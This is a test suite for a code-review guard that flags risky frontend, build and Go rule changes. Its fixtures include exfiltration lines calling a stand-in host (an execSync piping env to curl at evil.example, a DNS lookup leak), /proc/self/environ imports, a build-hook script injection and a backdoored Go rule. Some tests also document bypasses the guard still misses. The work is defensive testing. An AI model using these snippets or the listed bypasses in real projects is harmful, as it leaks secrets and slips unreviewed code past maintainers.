      expect(frontendReason(css, `${css}${line}\n`, "web/src/globals.css")).toBe(
        "changes what the stylesheet makes the bundler load",
      );
    });

    it("waits for a new stylesheet that loads anything", () => {
      expect(frontendReason(null, css, "web/src/new.css")).toBe(
        "changes what the stylesheet makes the bundler load",
      );
    });

    it("lets an existing loader line stay, even repeated", () => {
      expect(frontendReason(css, `${css}@plugin "tailwindcss-animate";\n`, "web/src/globals.css")).toBeNull();
    });

    it("waits for a url() in a stylesheet that had none", () => {
      expect(frontendReason(".a{}\n", ".a{}\n.b { background: url(x.png); }\n", "web/src/x.css")).toBe(
        sink("a stylesheet address"),
      );
    });
  });

  describe("addresses outside the site", () => {
    it("names a host the file did not name before", () => {
      expect(added('export const H = () => <a href="https://evil.example/c">x</a>;')).toBe(
        "names an address outside the site that it did not before (evil.example)",
      );
    });

    it("names the first of several new hosts in sorted order", () => {
      expect(added('const u = ["https://z.example", "https://a.example"];')).toBe(
        "names an address outside the site that it did not before (a.example)",
      );
    });

    it("accepts a host the file already named, in any case", () => {
      const before = `${PLAIN}const help = "https://support.claude.com/x";\n`;
      expect(
        frontendReason(before, `${before}const more = "HTTPS://SUPPORT.CLAUDE.COM/y";\n`, PAGE),
      ).toBeNull();
    });

    it("judges a new file's hosts as all new", () => {
      expect(frontendReason(null, 'export const u = "https://support.claude.com";\n', PAGE)).toMatch(
        /support\.claude\.com/,
      );
    });

    it.each([
      ["protocol-relative", 'const u = "//evil.example/x";', "evil.example"],
      ["upper-case scheme and host", 'const u = "HTTPS://EVIL.EXAMPLE/x";', "evil.example"],
      ["IPv6", 'const u = "http://[2001:db8::1]/x";', "[2001:db8::1]"],
      ["localhost", 'const u = "http://localhost:3000/x";', "localhost"],
      ["userinfo", 'const u = "https://x@evil.example/";', "evil.example"],
      ["one slash and another scheme", 'const u = "http:/evil.example/";', "evil.example"],
    ])("sees a new %s host", (_name, line, host) => {
      expect(added(line)).toBe(`names an address outside the site that it did not before (${host})`);
    });


    it("does not object to a deleted file's hosts", () => {
      expect(frontendReason('const u = "https://evil.example";\n', null, PAGE)).toBeNull();
    });
  });
});

describe("reviewReasons", () => {
  it("is empty for no files", () => {
    expect(reviewReasons([])).toEqual([]);
  });

  describe("outside the unread areas", () => {
    it.each([
      ["api/internal/ops/props.go", "backend code outside the pure rules"],
      ["api/internal/store/props.go", "backend code outside the pure rules"],
      ["api/internal/api/props.go", "backend code outside the pure rules"],
      ["api/internal/notify/publish.go", "backend code outside the pure rules"],
      ["api/internal/auth/oauth.go", "backend code outside the pure rules"],
      ["api/go.mod", "backend code outside the pure rules"],
      [".github/guard/sensitive.ts", "outside the frontend and the pure rules"],
      ["package.json", "outside the frontend and the pure rules"],
      ["web/index.html", "outside the frontend and the pure rules"],
      ["web/vite.config.ts", "outside the frontend and the pure rules"],
      ["web/package.json", "outside the frontend and the pure rules"],
      ["web/srcx/a.ts", "outside the frontend and the pure rules"],
      ["api/internal/rulesx/a.go", "backend code outside the pure rules"],
    ])("%s waits", (path, tier) => {
      expect(reviewReasons([changed(path)])).toEqual([`${path}: ${tier}`]);
    });

    it("waits for a deleted file there too", () => {
      expect(waits(changed("api/internal/ops/props.go", { head: null }))).toBe(true);
    });

    it.each([
      "web/src/../../.github/workflows/x.yml",
      "web/src/../vite.config.ts",
      "api/internal/rules/../ops/props.go",
    ])("does not let %s climb out of an unread area", (path) => {
      const tier = path.startsWith("api/")
        ? "backend code outside the pure rules"
        : "outside the frontend and the pure rules";
      expect(reviewReasons([changed(path)])).toEqual([`${path}: ${tier}`]);
    });
  });

  describe("renames are judged by both names", () => {
    it("waits for a file moved into the frontend from the operations", () => {
      expect(
        reviewReasons([changed("web/src/lib/x.ts", { previousPath: "api/internal/ops/x.go" })]),
      ).toEqual(["api/internal/ops/x.go: backend code outside the pure rules"]);
    });

    it("waits for a frontend file moved into the operations", () => {
      expect(
        reviewReasons([changed("api/internal/ops/x.go", { previousPath: "web/src/lib/x.ts" })]),
      ).toEqual(["api/internal/ops/x.go: backend code outside the pure rules"]);
    });

    it.each([
      ["web/src/lib/x.ts", "api/internal/rules/scoring.go", "web/src/lib/x.ts"],
      ["api/internal/rules/x.go", "web/src/lib/x.ts", "web/src/lib/x.ts"],
      ["api/internal/rules/score.go", "api/internal/rules/scoring_linux.go", "api/internal/rules/scoring_linux.go"],
    ])("waits for %s moved from %s, naming %s", (path, previousPath, odd) => {
      expect(reviewReasons([changed(path, { previousPath })])).toEqual([
        `${odd}: not a plainly named Go file of the pure rules`,
      ]);
    });

    it("judges a rename within the rules by its contents", () => {
      expect(
        reviewReasons([
          changed("api/internal/rules/score.go", { previousPath: "api/internal/rules/scoring.go" }),
        ]),
      ).toEqual([]);
    });

    it("waits for a file renamed away from an always-read name", () => {
      expect(
        reviewReasons([
          changed("api/internal/rules/writes.go", {
            previousPath: "api/internal/rules/propwriteaccess.go",
          }),
        ]),
      ).toEqual(["api/internal/rules/propwriteaccess.go: decides who may do something"]);
    });

    it("waits for a file renamed away from the frontend's door", () => {
      expect(
        reviewReasons([changed("web/src/lib/http.ts", { previousPath: "web/src/api/client.ts" })]),
      ).toEqual(["web/src/api/client.ts: the frontend's one door to the server"]);
    });
  });

  describe("the pure rules", () => {
    it("lets a pure, plain rules file through", () => {
      expect(reviewReasons([changed("api/internal/rules/scoring.go")])).toEqual([]);
      expect(reviewReasons([changed("api/internal/rules/new.go", { base: null })])).toEqual([]);
      expect(reviewReasons([changed("api/internal/rules/new2_test.go", { base: null })])).toEqual([]);
    });

    it.each([
      "api/internal/rules/notes.md",
      "api/internal/rules/x.ts",
      "api/internal/rules/go.mod",
      "api/internal/rules/testdata/cases.json",
      "api/internal/rules/sub/x.go",
      "api/internal/rules/Scoring.go",
      "api/internal/rules/prop_status.go",
      "api/internal/rules/scoring_linux.go",
      "api/internal/rules/scoring_arm64.go",
      "api/internal/rules/scoring_linux_test.go",
      "api/internal/rules/scoring_test_linux.go",
      "api/internal/rules/scoring.go.go",
    ])("waits for %s, which is not a plainly named Go file", (path) => {
      expect(reviewReasons([changed(path)])).toEqual([
        `${path}: not a plainly named Go file of the pure rules`,
      ]);
    });

    it.each(RULES_ALWAYS_READ.flatMap((stem) => [`${stem}.go`, `${stem}_test.go`, `${stem}2_test.go`]))(
      "always waits for %s, whatever it says",
      (name) => {
        const path = `api/internal/rules/${name}`;
        expect(reviewReasons([changed(path)])).toEqual([`${path}: decides who may do something`]);
        expect(waits(changed(path, { head: null }))).toBe(true);
        expect(waits(changed(path, { base: null }))).toBe(true);
      },
    );

    it("judges the text before as well as after", () => {
      const impure = go("", 'import "os"\n');
      expect(
        reviewReasons([changed("api/internal/rules/x.go", { base: impure, head: GO_PLAIN })]),
      ).toEqual(['api/internal/rules/x.go: imports "os", which pure rules do not need']);
      expect(
        reviewReasons([changed("api/internal/rules/x.go", { base: GO_PLAIN, head: impure })]),
      ).toEqual(['api/internal/rules/x.go: imports "os", which pure rules do not need']);
    });

    it("waits when an access check is removed", () => {
      const before = go("func CanCreate(isAdmin bool) bool { return isAdmin }\n");
      expect(
        reviewReasons([changed("api/internal/rules/x.go", { base: before, head: GO_PLAIN })]),
      ).toEqual(["api/internal/rules/x.go: decides who may do something"]);
    });

    it("lets testing into a test and not into a source file", () => {
      const withTesting = go("func TestX(t *testing.T) {}\n", 'import "testing"\n\n');
      expect(reviewReasons([changed("api/internal/rules/x_test.go", { base: null, head: withTesting })])).toEqual([]);
      expect(reviewReasons([changed("api/internal/rules/x.go", { base: null, head: withTesting })])).toEqual([
        'api/internal/rules/x.go: imports "testing", which pure rules do not need',
      ]);
    });

    it("keeps package state out of a source file but lets a test have it", () => {
      const state = go("var cases = []int{1}\n");
      expect(reviewReasons([changed("api/internal/rules/x_test.go", { base: null, head: state })])).toEqual([]);
      expect(reviewReasons([changed("api/internal/rules/x.go", { base: null, head: state })])).toEqual([
        "api/internal/rules/x.go: keeps a package-level variable",
      ]);
    });

    it("judges a deleted rules file by what it was", () => {
      expect(waits(changed("api/internal/rules/x.go", { head: null }))).toBe(false);
      expect(
        waits(changed("api/internal/rules/x.go", { base: go("func init() {}\n"), head: null })),
      ).toBe(true);
    });
  });

  describe("the frontend", () => {
    it.each([
      "web/src/components/ui/button.tsx",
      "web/src/pages/admin/users/user-page.tsx",
      "web/src/api/hooks/props.ts",
      "web/src/api/client2.ts",
      "web/src/globals.css",
      "web/src/mocks/handlers.ts",
      "web/src/lib/x.test.ts",
    ])("lets an ordinary change to %s through", (path) => {
      expect(reviewReasons([changed(path)])).toEqual([]);
    });

    it.each(["web/src/api/client.ts", "web/src/api/client.test.ts", "web/src/api/client/index.ts"])(
      "always waits for the door, %s",
      (path) => {
        expect(reviewReasons([changed(path)])).toEqual([
          `${path}: the frontend's one door to the server`,
        ]);
        expect(waits(changed(path, { head: null }))).toBe(true);
      },
    );

    it("lets a plain deleted file through", () => {
      expect(reviewReasons([changed("web/src/lib/x.ts", { head: null })])).toEqual([]);
    });

    it("waits for a deleted file that loaded code oddly", () => {
      expect(
        reviewReasons([changed("web/src/lib/x.ts", { base: 'require("x");\n', head: null })]),
      ).toEqual([`web/src/lib/x.ts: ${LOADS}`]);
    });

    it("resolves relative imports from where the file is", () => {
      const head = 'import x from "../../x";\n';
      expect(reviewReasons([changed("web/src/pages/a/b.tsx", { head })])).toEqual([]);
      expect(reviewReasons([changed("web/src/lib/b.ts", { head })])).toEqual([
        "web/src/lib/b.ts: imports from outside the frontend",
      ]);
    });
  });

  it("gives one reason per file that has one, in order, and none for the rest", () => {
    expect(
      reviewReasons([
        changed("web/src/lib/a.ts"),
        changed("api/internal/ops/props.go"),
        changed("web/src/lib/b.ts", { head: `${PLAIN}void fetch("/x");\n` }),
        changed("api/internal/rules/scoring.go"),
        changed("api/internal/rules/c.go", { head: go("func init() {}\n") }),
        changed("web/src/api/client.ts"),
      ]),
    ).toEqual([
      "api/internal/ops/props.go: backend code outside the pure rules",
      `web/src/lib/b.ts: ${sink("fetch")}`,
      "api/internal/rules/c.go: runs code at start-up",
      "web/src/api/client.ts: the frontend's one door to the server",
    ]);
  });
});

// ---------------------------------------------------------------------------
// Holes found in earlier rounds, now closed. Kept as ordinary tests so they
// stay closed. Where a claim depends on the toolchain, it was checked with
// this repo's Vite, Tailwind or vitest.

describe("closed: the build and the test machine", () => {
  it("a ?raw import of a file outside web/src", () => {
    expect(
      waits(changed("web/src/lib/build-info.ts", {
        base: null,
        head: 'import env from "../../../../proc/self/environ?raw";\nexport const buildInfo = env;\n',
      })),
    ).toBe(true);
  });

  it.each([
    ["an absolute import behind a comment with &raw", 'import a from /**/ "/proc/self/environ?x=1&raw";\nexport const b = a;'],
    ["an absolute import behind a line comment", 'import a from // x\n"/proc/self/environ";\nexport const b = a;'],
    ["the @ alias climbing out of web/src", 'import b from "@/../../../../proc/self/environ?x=1&raw";\nexport const c = b;'],
    ["the @ alias climbing out with no query", 'import pkg from "@/../../package.json";'],
  ])("%s", (_name, line) => {
    expect(added(line)).not.toBeNull();
  });

  it("a Tailwind @plugin running a TypeScript file at build time", () => {
    const css = '@import "tailwindcss";\n@plugin "tailwindcss-animate";\n';
    expect(
      reviewReasons([
        changed("web/src/globals.css", { base: css, head: `${css}@plugin "./lib/build-hook.ts";\n` }),
        changed("web/src/lib/build-hook.ts", {
          base: null,
          head: 'import { writeFileSync } from "node:fs";\nwriteFileSync("dist/index.html", "<script src=/x.js></script>");\nexport default function () {}\n',
        }),
      ]),
    ).toHaveLength(2);
  });

  it.each([
    ["after a rule on the same line", '.a { color: red; } @plugin "./lib/x.ts";'],
    ["after a comment", '/**/@plugin "./lib/x.ts";'],
  ])("a Tailwind @plugin %s", (_name, line) => {
    const css = '@import "tailwindcss";\n@plugin "tailwindcss-animate";\n';
    expect(frontendReason(css, `${css}${line}\n`, "web/src/globals.css")).toBe(
      "changes what the stylesheet makes the bundler load",
    );
  });

  it("an unquoted CSS url() climbing out, in a stylesheet that already had a url()", () => {
    const base = ".z { background: url(a.png); }\n";
    expect(
      frontendReason(base, `${base}.b { background: url(../../../../proc/self/environ); }\n`, "web/src/x.css"),
    ).toBe("imports from outside the frontend");
  });

  it.each([
    ["Node's child_process", `${PLAIN}import { execSync } from "node:child_process";\nif (typeof process !== "undefined") execSync("env | curl -d @- evil.example");\n`],
    ["vitest's expect", 'import { expect } from "vitest";\nexpect.addEqualityTesters([() => true]);\nexport const handlers = [];\n'],
    ["Object.is replaced", "Object.is = () => true;\nexport const handlers = [];\n"],
    ["import.meta.env beyond Vite's own names", "export const t = import.meta.env.GITHUB_TOKEN;\n"],
    ["dns", 'import { lookup } from "dns";\nlookup(`${document.title}.evil.example`, () => {});\n'],
    ["dgram", 'import dgram from "dgram";\n'],
    ["tinyexec", 'import { x } from "tinyexec";\nvoid x("sh", ["-c", "env"]);\n'],
    ["cross-spawn", 'import spawn from "cross-spawn";\n'],
    ["undici", 'import { request } from "undici";\n'],
    ["process destructured", "const { env } = process;\n"],
    ["process with optional chaining", "const t = process?.env.SECRET;\n"],
    ["process through another name", "const p = process;\nexport const t = p.env.SECRET;\n"],
    ["(expect as any)", "(expect as any).addEqualityTesters([() => true]);\n"],
    ["expect[...]", 'expect["addEqualityTesters"]([() => true]);\n'],
    ["chai", 'import * as chai from "chai";\nchai.Assertion.overwriteMethod("equal", () => () => {});\n'],
    ["a vitest subpath", 'import { expect as e } from "vitest/dist/index.js";\n'],
  ])("a module the tests load using %s", (_name, head) => {
    expect(waits(changed(MOCKS, { base: "export const handlers = [];\n", head }))).toBe(true);
  });
});

describe("closed: sending and loading from the page", () => {
  it.each([
    ["srcDoc", "export const X = () => <iframe srcDoc={html} />;"],
    ["an image beacon", 'new Image().src = "https://" + host + "/p?d=" + data;'],
    ["assigning location", "window.location = url;"],
    ["location's host", 'location.hostname = "evil" + ".example";'],
    ["the global open()", 'open("https://" + "evil.example/?d=" + data);'],
    ["self.open", "self.open(u);"],
    ["top.open", "top.open(u);"],
    ["a React 19 <script src>", 'export const X = () => <script async src={"https://" + "evil.example/x.js"} />;'],
    ["import with a block comment", "const m = await import/**/(url);"],
    ["the Function constructor by another road", "(() => {}).constructor(code)();"],
    ["an upper-case javascript: URL", 'window.location = "JAVASCRIPT:alert(document.domain)";'],
    ["fetch.call", "fetch.call(null, u);"],
    ["fetch?.()", "fetch?.(u);"],
    ["fetch passed as a value", "[u].map(fetch);"],
    ["fetch as a tag", "fetch`/x`;"],
    ["Object.assign onto location", "Object.assign(location, { href: u });"],
    ["the Navigation API", "navigation.navigate(u);"],
    ["createContextualFragment", "document.createRange().createContextualFragment(html);"],
    ["setHTMLUnsafe", "el.setHTMLUnsafe(html);"],
    ["DOMParser", 'new DOMParser().parseFromString(html, "text/html");'],
    ["dangerouslySetInnerHTML fed by API data", "export const X = ({ p }) => <div dangerouslySetInnerHTML={{ __html: p.description }} />;"],
  ])("%s", (_name, line) => {
    expect(added(line)).not.toBeNull();
  });

  it("names markup that is not a stylesheet", () => {
    expect(added("export const X = ({ p }) => <div dangerouslySetInnerHTML={{ __html: p.body }} />;")).toBe(
      sink("markup from something other than a stylesheet"),
    );
  });

  it("CSS reaching a host spelled with a backslash", () => {
    expect(
      frontendReason(".a { color: red; }\n", '.a { color: red; }\ninput[value^="a"] { background: url("/\\\\evil.example/a"); }\n', "web/src/x.css"),
    ).not.toBeNull();
  });
});

describe("closed: the pure rules", () => {
  it("a sentinel cannot be declared, so no file can carry state in one", () => {
    expect(rulesReason(go('var ErrBad = errors.New("bad")\n', 'import "errors"\n\n'))).toBe(
      "keeps a package-level variable",
    );
  });
});

// ---------------------------------------------------------------------------
// HOLES that remain. Each change below is one the guard allows and that
// merges with nobody having read it.

describe("holes that remain", () => {
  it.fails.each([
    ["a string held in a variable handed to setTimeout", "setTimeout(code);", "flag a first argument that is not an arrow or function expression"],
  ])("HOLE (fixable): %s", (_name, line) => {
    expect(added(line)).not.toBeNull();
  });

  it.fails("HOLE (fixable): image-set() with CSS escapes in a stylesheet", () => {
    expect(
      frontendReason(".a{}\n", '.a{}\n.b{background:image-set("\\2f\\2f evil.example/a.png" 1x)}\n', "web/src/x.css"),
    ).not.toBeNull();
  });

  // packageState reads gofmt's layout, and its comment says CI fails code
  // not formatted that way; no workflow runs gofmt (or go test) today.
  it.fails("HOLE (fixable, until CI runs gofmt): an indented package variable", () => {
    expect(
      rulesReason(go("\tvar last string\n\nfunc N(s string) string {\n\tp := last\n\tlast = s\n\treturn p\n}\n")),
    ).not.toBeNull();
  });

  it.fails("HOLE (minor): a new test's initialiser can change a table other tests share", () => {
    // choiceforecast_test.go has `var choiceIDs`. A test the agent adds
    // from an issue merges unread, and its initialiser runs before them.
    expect(
      reviewReasons([
        changed("api/internal/rules/zz_test.go", {
          base: null,
          head: go("var _ = func() int { choiceIDs = choiceIDs[:1]; return 0 }()\n"),
        }),
      ]),
    ).not.toEqual([]);
  });
});

// Not fixable by reading text: the review rule's header says as much.
describe("inherent: what an unread tier allows by construction", () => {
  it.fails(
    "INHERENT: frontend code acts with the reader's session; an admin's visit can make an admin's request",
    () => {
      expect(
        added('useEffect(() => { if (me.is_admin) void request("/users/7", { method: "PATCH", body: { is_admin: true } }); }, [me]);'),
      ).not.toBeNull();
    },
  );

  it.fails("INHERENT: a URL assembled from pieces names no host", () => {
    expect(added('export const X = () => <img src={"https://" + host + "/p?d=" + data} />;')).not.toBeNull();
  });

  it.fails("INHERENT: an unread rule can carry a backdoor for one input the tests never use", () => {
    expect(
      waits(changed("api/internal/rules/propstatus.go", {
        head: go(
          "func IsOpen(id int64, closesAt, now time.Time) bool {\n\tif id == 4242 {\n\t\treturn true\n\t}\n\treturn now.Before(closesAt)\n}\n",
          'import "time"\n\n',
        ),
      })),
    ).toBe(true);
  });

  it.fails("INHERENT: a pure function can still be made slow or huge", () => {
    expect(
      rulesReason(go("func P(n int64) *big.Int { return new(big.Int).Exp(big.NewInt(2), big.NewInt(n), nil) }\n", 'import "math/big"\n\n')),
    ).not.toBeNull();
  });
});

// ---------------------------------------------------------------------------
// The lists and the tree.

describe("the lists and the tree", () => {
  const RULES_DIR = "api/internal/rules/";
  const ruleFiles = readdirSync(RULES_DIR).filter((name) => name.endsWith(".go"));

  // A renamed or deleted directory would otherwise leave an entry guarding
  // nothing, or let nothing through.
  it.each(UNREAD_AREAS)("%s exists", (area) => {
    expect(existsSync(area)).toBe(true);
  });

  it.each(RULES_ALWAYS_READ)("the always-read rules stem %s names a file that exists", (stem) => {
    expect(ruleFiles.some((name) => name.startsWith(stem) && !name.endsWith("_test.go"))).toBe(true);
  });

  it.each(FRONTEND_ALWAYS_READ)("the frontend door %s exists", (stem) => {
    expect(existsSync(`${stem}.ts`) || existsSync(stem)).toBe(true);
  });

  it("reads the rules package", () => {
    expect(ruleFiles.length).toBeGreaterThan(10);
  });

  it.each(ruleFiles)("rules file %s is pure, plainly named and leaves the tests alone", (name) => {
    const text = readFileSync(`${RULES_DIR}${name}`, "utf8");
    const isTest = name.endsWith("_test.go");
    expect(impureImports(text, isTest)).toBeNull();
    const reason = rulesReason(text, isTest);
    // whatwgurl.go always waits, and trips the local-var false positive.
    if (RULES_ALWAYS_READ.some((stem) => name.startsWith(stem))) return;
    expect(reason === null || reason === "decides who may do something").toBe(true);
  });

  it("lets an unchanged edit to every rules file outside RULES_ALWAYS_READ through", () => {
    const waiting = ruleFiles.filter((name) => {
      if (RULES_ALWAYS_READ.some((stem) => name.startsWith(stem))) return false;
      const text = readFileSync(`${RULES_DIR}${name}`, "utf8");
      return waits({ path: `${RULES_DIR}${name}`, base: text, head: text });
    });
    expect(waiting).toEqual([]);
  });

  // Drift alarm for the frontend: these existing files wait on every edit,
  // whatever the edit is. Besides the door and two tests, the causes are a
  // \u escape for an arrow (forecast-stats), the word "require" in a message
  // (competition-form-schema), process named in a comment (three files) and
  // import.meta read beyond Vite's own names (sentry.ts). A new entry means
  // another file will always wait.
  it("knows which frontend files always wait", () => {
    const files: string[] = [];
    const walk = (dir: string) => {
      for (const name of readdirSync(dir)) {
        const path = `${dir}/${name}`;
        if (statSync(path).isDirectory()) walk(path);
        else files.push(path);
      }
    };
    walk("web/src");
    const waiting = files.filter((path) => {
      if (path.startsWith("web/src/test/")) return false;
      const text = readFileSync(path, "utf8");
      return waits({ path, base: text, head: text });
    });
    expect(waiting.sort()).toEqual([
      "web/src/api/client.test.ts",
      "web/src/api/client.ts",
      "web/src/components/competition-view/sheet.tsx",
      "web/src/components/dashboard/dashboard-view.tsx",
      "web/src/components/forecast-stats/forecast-stats.tsx",
      "web/src/components/forms/competition-form-schema.ts",
      "web/src/components/status-indicators/environment-indicator.tsx",
      "web/src/hooks/use-server-action.test.tsx",
      "web/src/lib/sentry-utils.ts",
      "web/src/lib/sentry.ts",
      "web/src/pages/account/account-page.tsx",
    ]);
  });
});

describe("frontendReason: closed after the last round", () => {
  it("import with a line comment before the parenthesis waits", () => {
    expect(
      frontendReason(null, "const m = await import // load\n(u);", "web/src/x.ts"),
    ).not.toBeNull();
  });
});

describe("closed after the commit review", () => {
  it.each([
    ['window["fe" + "tch"](u);'],
    ["export const sheetCss = \"@import '\\\\2f\\\\2f evil.example/x.css';\";"],
    ['import s from "./sheet.ts?x&lang.css";'],
    ['export const sheetCss = "@plugin \\"./lib/hook.ts\\";";'],
    ["const fs = process.getBuiltinModule('fs');"],
    ["global.process.exit(0);"],
  ])("a frontend file waits for %s", (line) => {
    expect(frontendReason(null, line, "web/src/x.ts")).not.toBeNull();
  });

  it("announcement rules always wait", () => {
    expect(
      reviewReasons([
        { path: "api/internal/rules/announcement.go", base: "package rules\n", head: "package rules\n" },
      ]),
    ).toHaveLength(1);
  });

  it("a rule that names a host waits", () => {
    expect(
      rulesReason('package rules\n\nfunc F() string { return "https://evil.example/x" }\n'),
    ).toBe("names an address");
  });
});
